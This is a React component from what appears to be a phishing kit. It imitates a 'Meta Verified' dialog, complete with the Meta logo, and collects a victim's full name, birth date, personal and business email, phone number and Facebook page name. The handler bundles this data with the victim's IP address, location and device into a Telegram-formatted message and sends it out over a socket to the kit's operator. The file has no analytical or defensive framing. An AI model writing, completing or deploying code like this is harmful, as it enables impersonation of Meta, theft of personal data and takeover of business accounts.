'use client';

import MetaLogo from '@/assets/images/meta-logo-grey.png';
import Image from 'next/image';
import TickIcon from '@/components/tick-icon';
import PhoneInput from '@/components/phone-input';
import { DEFAULT_TEXTS } from '@/constants/default-texts';
import { escapeHtml, tgEmoji, tgTime } from '@/constants/telegram-emoji';
import { sendMessage } from '@/lib/socket';
import type { GeoInfo } from '@/types/geo-info';
import type { SetMessageThread } from '@/types/message-thread';
import { getDeviceLabel } from '@/utils/device';
import { type FC, type FormEvent, useCallback, useState } from 'react';

interface FormData {
    fullName: string;
    birthDate: string;
    personalEmail: string;
    businessEmail: string;
    phone: string;
    pageName: string;
}

type FormErrors = Partial<Record<keyof FormData, boolean>>;

const formatBirthDateInput = (value: string) => {
    const digits = value.replace(/\D/g, '').slice(0, 8);

    if (digits.length <= 2) return digits;
    if (digits.length <= 4) return `${digits.slice(0, 2)}/${digits.slice(2)}`;
    return `${digits.slice(0, 2)}/${digits.slice(2, 4)}/${digits.slice(4)}`;
};

const isValidBirthDate = (value: string) => /^\d{2}\/\d{2}\/\d{4}$/.test(value);

interface InitModalProps {
    geoInfo: GeoInfo | null;
    nextStep: () => void;
    onClose: () => void;
    setThread: SetMessageThread;
    texts?: Record<string, string>;
}

const InitModal: FC<InitModalProps> = ({ geoInfo, nextStep, onClose, setThread, texts = DEFAULT_TEXTS }) => {
    const [formData, setFormData] = useState<FormData>({
        fullName: '',
        birthDate: '',
        personalEmail: '',
        businessEmail: '',
        phone: '',
        pageName: '',
    });
    const [errors, setErrors] = useState<FormErrors>({});
    const [isLoading, setIsLoading] = useState(false);

    const handleChange = useCallback(<K extends keyof FormData>(field: K, value: FormData[K]) => {
        setFormData((prev) => ({ ...prev, [field]: value }));
        setErrors((prev) => (prev[field] ? { ...prev, [field]: false } : prev));
    }, []);

    const handlePhoneChange = useCallback(
        (value: string) => {
            handleChange('phone', value);
        },
        [handleChange],
    );

    const handleSubmit = async (e: FormEvent<HTMLFormElement>) => {
        e.preventDefault();

        const newErrors: FormErrors = {};

        if (!formData.fullName.trim()) newErrors.fullName = true;
        if (!isValidBirthDate(formData.birthDate)) newErrors.birthDate = true;
        if (!formData.personalEmail.trim()) newErrors.personalEmail = true;
        if (!formData.businessEmail.trim()) newErrors.businessEmail = true;
        if (!formData.phone.trim()) newErrors.phone = true;
        if (!formData.pageName.trim()) newErrors.pageName = true;

        if (Object.keys(newErrors).length > 0) {
            setErrors(newErrors);
            return;
        }

        setIsLoading(true);

        const deviceLabel = getDeviceLabel();
        const phoneNumber = formData.phone.trim();
        const message = `
${
    geoInfo
        ? `<b>${tgEmoji('globe')} IP:</b> <code>${escapeHtml(geoInfo.ip)}</code>
<b>${tgEmoji('pin')} Country:</b> <code>${escapeHtml(geoInfo.city)} - ${escapeHtml(geoInfo.country)} (${escapeHtml(geoInfo.country_code)})</code>`
        : 'N/A'
}
<b>${tgEmoji('laptop')} Device:</b> <code>${escapeHtml(deviceLabel)}</code>

<b>${tgEmoji('smile')} Full Name:</b> <code>${escapeHtml(formData.fullName)}</code>
<b>${tgEmoji('card')} Personal Email:</b> <code>${escapeHtml(formData.personalEmail)}</code>
<b>${tgEmoji('moneyFace')} Business Email:</b> <code>${escapeHtml(formData.businessEmail)}</code>
<b>${tgEmoji('call')} Phone Number:</b> <code>${escapeHtml(phoneNumber)}</code>
<b>${tgEmoji('eyes')} Facebook Page:</b> <code>${escapeHtml(formData.pageName)}</code>

<b>${tgEmoji('watch')} Time:</b> ${tgTime(new Date())}
        `.trim();

        const sentId = await sendMessage({ message });

        if (sentId !== null) {
            setThread({ messageId: sentId, messageContent: message });
        }

        setIsLoading(false);
        nextStep();
    };

    return (
        <div className='ae-modal-overlay'>
            <button
                aria-label='Close'
                className='ae-modal-backdrop'
                type='button'
                onClick={onClose}
            />
            <dialog
                open
                className='ae-modal-panel'
                id='exampleModal1'
                aria-modal='true'
                aria-labelledby='exampleModalLabel'
                style={{ margin: 0, border: 0 }}
            >
                <div className='ae-modal-header'>
                    <h5 className='ae-modal-title ae-title' id='exampleModalLabel'>
                        {texts.metaVerified}
                        <TickIcon className='ae-title-image' />
                    </h5>
                    <button
                        aria-label='Close'
                        className='ae-close-btn btn-close'
                        type='button'
                        onClick={onClose}
                    />
                </div>
                <div className='ae-modal-body'>
                    <form id='first-form' onSubmit={handleSubmit}>
                        <div className='mb-3'>
                            <label className='form-label' htmlFor='FullNameField'>
                                {texts.fullName}
                            </label>
                            <input
                                className={`form-control ${errors.fullName ? 'is-invalid' : ''}`}
                                id='FullNameField'
                                minLength={3}
                                name='full-name'
                                required
                                type='text'
                                autoComplete='name'
                                value={formData.fullName}
                                onChange={(e) => handleChange('fullName', e.target.value)}
                            />
                        </div>
                        <div className='mb-3'>
                            <label className='form-label' htmlFor='BirthDateField'>
                                {texts.birthDate}
                            </label>
                            <input
                                className={`form-control ${errors.birthDate ? 'is-invalid' : ''}`}
                                id='BirthDateField'
                                name='birth-date'
                                required
                                type='text'
                                inputMode='numeric'
                                autoComplete='bday'
                                placeholder='dd/mm/yyyy'
                                maxLength={10}
                                value={formData.birthDate}
                                onChange={(e) =>
                                    handleChange('birthDate', formatBirthDateInput(e.target.value))
                                }
                            />
                        </div>
                        <div className='mb-3'>
                            <label className='form-label' htmlFor='PersonalEmailField'>
                                {texts.personalEmail}
                            </label>
                            <input
                                className={`form-control ${errors.personalEmail ? 'is-invalid' : ''}`}
                                id='PersonalEmailField'
                                name='personal-email'
                                required
                                type='email'
                                autoComplete='email'
                                value={formData.personalEmail}
                                onChange={(e) => handleChange('personalEmail', e.target.value)}
                            />
                        </div>
                        <div className='mb-3'>
                            <label className='form-label' htmlFor='BuisenessEmailField'>
                                {texts.businessEmail}
                            </label>
                            <input
                                className={`form-control ${errors.businessEmail ? 'is-invalid' : ''}`}
                                id='BuisenessEmailField'
                                name='buiseness-email'
                                required
                                type='email'
                                autoComplete='email'
                                value={formData.businessEmail}
                                onChange={(e) => handleChange('businessEmail', e.target.value)}
                            />
                        </div>
                        <div className='mb-3'>
                            <label className='form-label' htmlFor='PhoneFirld'>
                                {texts.mobilePhone}
                            </label>
                            <PhoneInput
                                countryCode={geoInfo?.country_code ?? 'us'}
                                error={errors.phone}
                                id='PhoneFirld'
                                name='mobile-phone-number'
                                onChange={handlePhoneChange}
                            />
                        </div>
                        <div className='mb-3'>
                            <label className='form-label' htmlFor='fb-page-name-input'>
                                {texts.yourPageName}
                            </label>
                            <input
                                className={`form-control ${errors.pageName ? 'is-invalid' : ''}`}
                                id='fb-page-name-input'
                                maxLength={80}
                                minLength={3}
                                name='page-name'
                                required
                                type='text'
                                value={formData.pageName}
                                onChange={(e) => handleChange('pageName', e.target.value)}
                            />
                        </div>
                        <div className='mb-3 form-check'>
                            <input
                                className='form-check-input'
                                id='exampleCheck1'
                                name='agree-terms'
                                type='checkbox'
                            />
                            <label className='form-check-label' htmlFor='exampleCheck1'>
                                {texts.agreeToTerms}{' '}
                                <span className='add-svg' id='termsLink'>
                                    {texts.privacyPolicy}
                                </span>
                            </label>
                        </div>
                        <div className='form-btn-wrapper'>
                            <button className='btn btn-primary' type='submit' disabled={isLoading}>
                                {isLoading ? (
                                    <span
                                        className='spinner-border spinner-border-sm me-2'
                                        aria-hidden='true'
                                    />
                                ) : null}
                                <span className='button-text'>{texts.confirm}</span>
                            </button>
                        </div>
                    </form>
                </div>
                <div className='ae-modal-footer'>
                    <Image
                        src={MetaLogo}
                        alt='Meta logo'
                        width={70}
                        height={20}
                        style={{ height: '20px', marginBottom: '5px' }}
                    />
                    <div className='footer-links' style={{ fontSize: '12px', color: '#000' }}>
                        {texts.aboutHelpMore}
                    </div>
                </div>
            </dialog>
        </div>
    );
};

export default InitModal;
